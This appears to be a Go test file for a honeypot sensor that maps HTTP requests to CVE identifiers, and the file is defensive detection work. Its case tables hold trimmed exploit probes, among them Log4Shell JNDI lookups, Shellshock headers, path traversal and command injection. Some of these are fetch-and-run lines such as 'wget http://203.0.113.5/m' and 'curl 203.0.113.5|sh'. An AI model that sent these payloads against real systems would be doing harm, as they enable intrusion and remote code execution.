package honeypot

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func TestSensorCVE(t *testing.T) {
	cases := []struct {
		name, method, target, body string
		hdr                        map[string]string
		want                       string
	}{
		{"php2shell", "POST", "/index.php", "--b\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n--b--", map[string]string{"Content-Type": "multipart/form-data; boundary=b"}, "CVE-2026-109618"},
		{"php2shell ua", "POST", "/", "a=1", map[string]string{"User-Agent": "php2shell-scan/1.0"}, "CVE-2026-109618"},
		{"weblogic proxy", "GET", "/weblogic//weblogic/..;/bea_wls_internal/ProxyServlet", "", nil, "CVE-2026-21962"},
		{"switchvox", "POST", "/pa", "<request><PhoneIP>1</PhoneIP></request>", nil, "CVE-2026-9586"},
		{"switchvox get", "GET", "/pa?PhoneIP=1", "", nil, ""},
		{"wordpress pear", "GET", "/wp-admin/?x=/usr/local/lib/php/pearcmd.php", "", nil, "CVE-2026-87902"},
		{"thinkphp pear", "GET", "/index.php?lang=../../../../usr/local/lib/php/pearcmd&+config-create+/x", "", nil, "CVE-2022-47945"},
		{"react2shell", "POST", "/", `{"then":"$1:__proto__:then","status":"resolved_model"}`, map[string]string{"Next-Action": "x"}, "CVE-2025-55182"},
		{"nextjs middleware", "GET", "/admin", "", map[string]string{"X-Middleware-Subrequest": "middleware:middleware"}, "CVE-2025-29927"},
		{"sharepoint", "POST", "/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx", "x=1", nil, "CVE-2025-53770"},
		{"sap", "POST", "/developmentserver/metadatauploader?CONTENTTYPE=MODEL&CLIENT=1", "x", nil, "CVE-2025-31324"},
		{"php-cgi", "POST", "/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "x", nil, "CVE-2024-4577"},
		{"php-cgi old", "POST", "/index.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "x", nil, "CVE-2012-1823"},
		{"panos", "GET", "/php/utils/x.php/.js.map", "", map[string]string{"X-PAN-AUTHCHECK": "off"}, "CVE-2024-0012"},
		{"log4shell", "GET", "/", "", map[string]string{"X-Api-Version": "${jndi:ldap://203.0.113.5/a}"}, "CVE-2021-44228"},
		{"log4shell path", "GET", "/$%7Bjndi:ldap://203.0.113.5/a%7D", "", nil, "CVE-2021-44228"},
		{"confluence ognl", "GET", "/%24%7B%28%23a%3D1%29%7D/", "", nil, "CVE-2022-26134"},
		{"apache traversal", "GET", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh", "", nil, "CVE-2021-41773"},
		{"proxylogon", "GET", "/ecp/x.js", "", map[string]string{"Cookie": "X-BEResource=a/b~1"}, "CVE-2021-26855"},
		{"gitlab", "POST", "/users/password", "user%5Bemail%5D%5B%5D=a%40b.c&user%5Bemail%5D%5B%5D=x%40y.z", nil, "CVE-2023-7028"},
		{"thinkphp", "GET", "/index.php?s=/Index/think%5Capp/invokefunction&function=call_user_func_array", "", nil, "CVE-2018-20062"},
		{"phpunit", "POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "x", nil, "CVE-2017-9841"},
		{"shellshock", "GET", "/cgi-bin/test.cgi", "", map[string]string{"User-Agent": "() { :; }; echo x"}, "CVE-2014-6271"},
		{"hnap", "POST", "/HNAP1/", "", map[string]string{"SOAPAction": "\"http://purenetworks.com/HNAP1/GetDeviceSettings/`id`\""}, "CVE-2015-2051"},
		{"hnap plain", "GET", "/HNAP1/", "", nil, ""},
		{"fortios", "GET", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession", "", nil, "CVE-2018-13379"},
		{"tomcat put", "PUT", "/abc.session", "x", nil, "CVE-2025-24813"},
		{"tomcat get", "GET", "/abc.session", "", nil, ""},
		{"plain", "GET", "/", "", nil, ""},
		{"wp login", "POST", "/wp-login.php", "log=admin&pwd=x", nil, ""},
		{"env", "GET", "/.env", "", nil, ""},
	}
	// H10
	cases = append(cases, []struct {
		name, method, target, body string
		hdr                        map[string]string
		want                       string
	}{
		{"netgear dgn", "GET", "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://203.0.113.5/m&curpath=/&currentsetting.htm=1", "", nil, "CVE-2024-12847"},
		{"four-faith", "POST", "/apply.cgi", "adj_time_sec=32&change_action=gozila_cgi&adj_time_year=%24%28id%29&submit_type=adjust_sys_time", nil, "CVE-2024-12856"},
		{"geovision", "POST", "/DateSetting.cgi", "dwTimeZone=2&szSrvIpAddr=time.windows.com;id", nil, "CVE-2024-11120"},
		{"edimax", "POST", "/camera-cgi/admin/param.cgi?action=update_ntp", "NTP_serverName=;id;", nil, "CVE-2025-1316"},
		{"ruckus", "GET", "/forms/doLogin?login_username=admin&password=password$(curl+203.0.113.5)", "", nil, "CVE-2023-25717"},
		{"dlink dsl", "GET", "/dnscfg.cgi?dnsPrimary=203.0.113.5&dnsSecondary=203.0.113.6&dnsDynamic=0", "", nil, "CVE-2026-0625"},
		{"dahua", "POST", "/RPC2_Login", `{"method":"global.login","params":{"userName":"admin","clientType":"NetKeyboard"}}`, nil, "CVE-2021-33044"},
		{"fortios ws", "GET", "/ws/cli/open?cols=162&rows=100&local_access_token=1", "", nil, "CVE-2024-55591"},
		{"sonicwall", "GET", "/cgi-bin/sslvpnclient?launchplatform=", "", map[string]string{"Cookie": "swap=AAAAAAAAAAAAAAAA"}, "CVE-2024-53704"},
		{"citrix formssso", "GET", "/gwtest/formssso?event=start&target=AAAA", "", nil, "CVE-2023-3519"},
		{"ivanti epmm 2026", "GET", "/mifs/c/appstore/fob/3/5/sha256:kid=1,st=x,et=y,h=gPath%5B%60id%60%5D/x.ipa", "", nil, "CVE-2026-1281"},
		{"cisco asa", "GET", "/+CSCOU+/../+CSCOE+/files/file_list.json?path=/sessions", "", nil, "CVE-2018-0296"},
		{"mitel", "GET", "/npm-pwg/..;/ReconcileWizard/reconcilewizard/sc/IDACall?isc_rpc=1", "", nil, "CVE-2024-41713"},
		{"ofbiz", "POST", "/webtools/control/forgotPassword/ProgramExport", "groovyProgram=x", nil, "CVE-2024-38856"},
		{"ofbiz xmlrpc", "POST", "/webtools/control/xmlrpc;/?USERNAME=&PASSWORD=&requirePasswordChange=Y", "<x/>", nil, "CVE-2023-49070"},
		{"cyberpanel", "PUT", "/dataBases/upgrademysqlstatus", `{"statusfile":"/dev/null; id; #"}`, nil, "CVE-2024-51567"},
		{"crushftp include", "POST", "/WebInterface/function/?command=zip&path=<INCLUDE>/etc/passwd</INCLUDE>", "x=1", nil, "CVE-2024-4040"},
		{"cleo", "POST", "/Synchronization", "x", map[string]string{"VLSync": "Retrieve;l=Ab1234-RQ0258;n=VLTrader;v=5.7.0.0;path=..\\..\\x"}, "CVE-2024-50623"},
		{"goanywhere 2023", "POST", "/goanywhere/lic/accept", "bundle=AAAA", nil, "CVE-2023-0669"},
		{"goanywhere 2025", "POST", "/goanywhere/lic/accept/0b1c2d3e-0000-0000-0000-000000000000", "x", nil, "CVE-2025-10035"},
		{"serv-u", "GET", "/?InternalDir=/../../../../windows&InternalFile=win.ini", "", nil, "CVE-2024-28995"},
		{"telerik rau", "GET", "/Telerik.Web.UI.WebResource.axd?type=rau", "", nil, "CVE-2019-18935"},
		{"jenkins cli", "POST", "/cli?remoting=false", "x", nil, "CVE-2024-23897"},
		{"gitlab exif", "POST", "/uploads/user", "--b\r\nContent-Disposition: form-data; name=\"file\"; filename=\"a.jpg\"\r\n\r\nAT&TFORM\x00\x00\x03\xafDJVMDIRM", nil, "CVE-2021-22205"},
		{"confluence restore", "POST", "/json/setup-restore.action", "x", nil, "CVE-2023-22518"},
		{"oracle oim", "GET", "/iam/governance/applicationmanagement/api/v1/applications/groovyscriptstatus;.wadl", "", nil, "CVE-2025-61757"},
		{"cacti", "GET", "/remote_agent.php?action=polldata&local_data_ids[0]=6&host_id=1&poller_id=`id`", "", nil, "CVE-2022-46169"},
		{"nacos", "POST", "/nacos/v1/auth/users?username=x&password=y", "", map[string]string{"User-Agent": "Nacos-Server"}, "CVE-2021-29441"},
		{"elastic script", "POST", "/_search?pretty", `{"size":1,"script_fields":{"x":{"script":"java.lang.Math.class.forName(\"java.lang.Runtime\")"}}}`, nil, "CVE-2015-1427"},
		{"tomcat put", "PUT", "/x.jsp/", "<% out.println(1); %>", nil, "CVE-2017-12615"},
		{"tomcat get", "GET", "/x.jsp/", "", nil, ""},
		{"xwiki", "GET", "/xwiki/bin/get/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D", "", nil, "CVE-2025-24893"},
		{"spip bigup", "POST", "/spip.php?page=spip_pass", "--b\r\nContent-Disposition: form-data; name=\"bigup_retrouver_fichiers\"\r\n\r\n1\r\n", nil, "CVE-2024-8517"},
		{"bricks", "POST", "/wp-json/bricks/v1/render_element", `{"postId":"1","nonce":"x"}`, nil, "CVE-2024-25600"},
		{"really simple ssl", "POST", "/?rest_route=/reallysimplessl/v1/two_fa/skip_onboarding", `{"user_id":1}`, nil, "CVE-2024-10924"},
		{"wp file manager", "POST", "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php", "cmd=upload", nil, "CVE-2020-25213"},
		{"ray", "POST", "/api/jobs/", `{"entrypoint":"curl 203.0.113.5|sh"}`, nil, "CVE-2023-48022"},
		{"ray get", "GET", "/api/jobs/", "", nil, ""},
		{"ollama pull", "POST", "/api/pull", `{"name":"http://203.0.113.5/x/y:../../../../etc/ld.so.preload"}`, nil, "CVE-2024-37032"},
		{"ollama pull normal", "POST", "/api/pull", `{"name":"llama3.2"}`, nil, ""},
		{"metro", "POST", "/open-url", `{"url":"cmd /c calc"}`, nil, "CVE-2025-11953"},
		{"ivanti epmm aft", "GET", "/mifs/c/aftstore/fob/3/5/x", "", nil, "CVE-2026-1340"},
		{"wp2shell", "POST", "/wp-json/batch/v1", `{"requests":[{"path":"/wp/v2/posts?author__not_in[]=1"}]}`, nil, "CVE-2026-63030"},
		{"wp2shell rest_route", "POST", "/?rest_route=/batch/v1", `{"requests":[{"path":"/wp/v2/users?author_exclude=1"}]}`, nil, "CVE-2026-63030"},
		{"wp batch normal", "POST", "/wp-json/batch/v1", `{"requests":[]}`, nil, ""},
		{"cpanel", "GET", "/", "", map[string]string{"Cookie": "whostmgrsession=%3aAbCdEf", "Authorization": "Basic cm9vdDp4"}, "CVE-2026-41940"},
		{"marimo", "GET", "/terminal/ws", "", map[string]string{"Upgrade": "websocket"}, "CVE-2026-39987"},
		{"marimo ws normal", "GET", "/ws", "", map[string]string{"Upgrade": "websocket"}, ""},
		{"langflow responses", "POST", "/api/v1/responses", `{"model":"x","input":"y"}`, nil, "CVE-2026-55255"},
		{"coldfusion rds", "POST", "/CFIDE/main/ide.cfm?ACTION=FILEIO", "x", nil, "CVE-2026-48282"},
		{"forticlient ems", "POST", "/api/v1/fabric_device_auth/fortigate/init", "{}", map[string]string{"X-SSL-CLIENT-VERIFY": "SUCCESS"}, "CVE-2026-35616"},
		{"sd-wan", "POST", "/%6a_security_check", "j_username=a", nil, "CVE-2026-76504"},
		{"sd-wan normal", "POST", "/j_security_check", "j_username=a", nil, ""},
		{"cisco ise", "GET", "/admin/API/mnt/Session/ActiveList", "", map[string]string{"Cookie": "APPSESSIONID=x"}, "CVE-2026-76460"},
		{"roller", "POST", "/roller-services/xmlrpc", "<value><ex:serializable>x</ex:serializable></value>", nil, "CVE-2026-129448"},
		{"gitlab file", "POST", "/api/v4/projects/1/uploads", "file.path=/etc/passwd&file.size=1", nil, "CVE-2026-85706"},
		{"harmlos", "GET", "/index.php?page=1", "", nil, ""},
		{"harmlos cli", "GET", "/client/login", "", nil, ""},
	}...)
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := httptest.NewRequest(c.method, c.target, strings.NewReader(c.body))
			r.Header.Set("User-Agent", "Mozilla/5.0")
			for k, v := range c.hdr {
				r.Header.Set(k, v)
			}
			if got := sensorCVE(r, []byte(c.body)); got != c.want {
				t.Fatalf("%q, erwartet %q", got, c.want)
			}
		})
	}
	// Liste: Nummern und Merkmale sauber (klein geschrieben, nie leer)
	for _, c := range sensorCVERules {
		if !strings.HasPrefix(c.id, "CVE-") || len(c.path)+len(c.has)+len(c.raw) == 0 {
			t.Errorf("Eintrag %+v", c)
		}
		for _, x := range append(append(append([]string{}, c.path...), c.has...), c.raw...) {
			if x == "" || x != strings.ToLower(x) {
				t.Errorf("%s: Merkmal %q", c.id, x)
			}
		}
	}
}

// An der Falle: Etikett im Detail, Art http:exploit; ein Forschungs-Scanner bleibt Forschung.
func TestSensorCVEEvent(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, ""}}})
	cl := &http.Client{Timeout: 5 * time.Second}
	base := "http://" + sensorAddrOf(p)

	sensorGet(t, cl, "POST", base+"/index.php", "Mozilla/5.0", "--b\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nx\r\n--b--",
		map[string]string{"Content-Type": "multipart/form-data; boundary=b"})
	e := rec.wait(t, func(e Event) bool { return e.Path == "/index.php" })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "cve=CVE-2026-109618") {
		t.Fatalf("%+v", e)
	}
	sensorGet(t, cl, "GET", base+"/_layouts/15/ToolPane.aspx", "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "", nil)
	e = rec.wait(t, func(e Event) bool { return strings.HasPrefix(e.Path, "/_layouts/") })
	if e.Kind != KindScannerResch || !strings.Contains(e.Detail, "cve=CVE-2025-53770") {
		t.Fatalf("%+v", e)
	}
	sensorGet(t, cl, "GET", base+"/.env", "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "", nil)
	e = rec.wait(t, func(e Event) bool { return e.Path == "/.env" })
	if e.Kind != KindScannerResch || !strings.Contains(e.Detail, "bait=env") {
		t.Fatalf("%+v", e)
	}
}

func TestStoreByCVE(t *testing.T) {
	s := newTestStore(t)
	ctx := context.Background()
	sink := s.Sink()
	now := time.Now()
	for i := 0; i < 3; i++ {
		sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPExploit, Src: ip("192.0.2.1"), Detail: "cve=CVE-2026-109618"})
	}
	sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPRCE, Src: ip("192.0.2.2"), Detail: "rce,cve=CVE-2018-20062,sni=a.example"})
	sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPExploit, Src: ip("192.0.2.3"), Detail: "path:/.env,cve=CVE-2026-109618"})
	sink(Event{Time: now, Service: SvcHTTP, Port: 80, Kind: KindHTTPScan, Src: ip("192.0.2.4"), Detail: "sni=cve=x.example"})
	if err := s.Flush(ctx); err != nil {
		t.Fatal(err)
	}
	st, err := s.Stats(ctx, now.Add(-time.Hour), 0)
	if err != nil {
		t.Fatal(err)
	}
	if len(st.ByCVE) != 2 || st.ByCVE[0].Key != "CVE-2026-109618" || st.ByCVE[0].Count != 4 || st.ByCVE[1].Key != "CVE-2018-20062" || st.ByCVE[1].Count != 1 {
		t.Fatalf("by cve: %+v", st.ByCVE)
	}
}
